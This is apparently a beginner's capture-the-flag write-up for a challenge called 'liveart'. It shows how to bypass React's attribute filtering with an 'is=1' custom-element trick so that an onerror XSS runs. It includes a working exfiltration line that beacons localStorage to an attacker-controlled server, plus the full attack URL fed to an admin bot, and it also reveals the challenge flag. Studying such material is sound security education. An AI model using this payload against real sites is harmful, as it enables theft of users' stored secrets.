# liveart — the beginner's walk-through

**Goal:** steal a secret that lives *inside another person's browser*. Here that
"person" is an automated admin bot, and the secret is its username — which is the
flag: `academy{beam_me_up_reacty_9a1c5ed9}`.

## The setup

- There's a drawing site. It has a "Send Me Fan Mail!" page where you paste a link.
- An **admin bot** opens whatever link you submit.
- The bot keeps its flag in **browser storage** (`localStorage`) on the address
  `http://localhost:4000` — *its own* localhost, inside *its own* browser.

## The one rule that makes this hard

Browser storage is **per-origin**. A page you host at `yoursite.com` cannot read
the storage belonging to `localhost:4000`. The only way to read that storage is to
get **your JavaScript to run on the `localhost:4000` page itself**.

So the whole game is: *make the bot run my code on its own localhost:4000.*

## Step 1 — find where the site puts your input into the page

One page takes values out of the URL and drops them straight onto an element:

```jsx
<img {...paramsFromTheURL} />
```

Whatever you put after `#` in the URL becomes attributes on that image. That's the
hole. If you could set `onerror="...evil..."`, the browser would run your code when
the image fails to load.

## Step 2 — the catch: React won't let you (at first)

The site uses React. React is protective: if you try to put `onerror="code"` on a
normal `<img>`, it throws it away. It only passes weird attributes through for
**custom elements** — HTML tags the browser doesn't recognise.

React's rule for "is this a custom element?": the tag name has a dash in it,
**or** the element has an attribute literally called `is`.

So we add `is=1` to the URL. Now React thinks the `<img>` is a custom element and
stops filtering — it writes our `onerror` straight into the page.

## Step 3 — make the image fail so `onerror` runs

We point the image at a nonsense source, `src=zzz`. The server answers that with a
web page (not an image), so the image can't load → `onerror` fires → our code runs.

## Step 4 — steal the storage and phone home

Our `onerror` code reads the bot's storage and sends it to a server we control:

```js
new Image().src = 'https://my-server/flag?f=' + encodeURIComponent(JSON.stringify(localStorage));
```

`new Image().src = ...` is a classic trick: it quietly makes a web request to our
server, with the stolen data glued onto the URL. We just read our server's logs.

## Step 5 — the whole attack is one link

```
http://localhost:4000/drawing/x#is=1&src=zzz&onerror=<our code, url-encoded>
```

We paste **that** into the fan-mail box. Notice it points at `localhost:4000` — the
bot's own address. When the bot opens it, the code runs on the bot's origin, reads
its storage, and beacons the flag to us.

## Why not the "official" way?

The intended solution is fancier: host your own page, stash code in `window.name`
(a special variable that survives jumping between sites), then bounce the bot to
localhost:4000. It works, but the site is slow to start up and the bot only waits a
few seconds — the bounce kept running out of time. Submitting the localhost link
**directly** skips the bounce and is more reliable. Same bug, fewer moving parts.

## The annoying part nobody warns you about

Most of the real effort wasn't the hack — it was getting a public server the bot
could reach:

- One free tunnel service's domain wouldn't resolve.
- `cloudflared` needed `--protocol http2` because its default (QUIC) was blocked.
- The Mac cached a "does-not-exist" DNS answer for a minute, so our own test said
  the tunnel was down when it wasn't.

Lesson: when the exploit looks right but "nothing happens," suspect the plumbing
(DNS, tunnels, timing) before you suspect the exploit.

## What to remember

- Secrets in a browser are locked to one **origin**; to read them you must run code
  **on that origin** (that's what XSS buys you).
- Frameworks like React filter dangerous attributes — but special cases (`is=`)
  can switch the filter off.
- `new Image().src` is a silent way to exfiltrate data.
- `window.name` carries data across a site-to-site jump (worth knowing even if we
  didn't need it here).
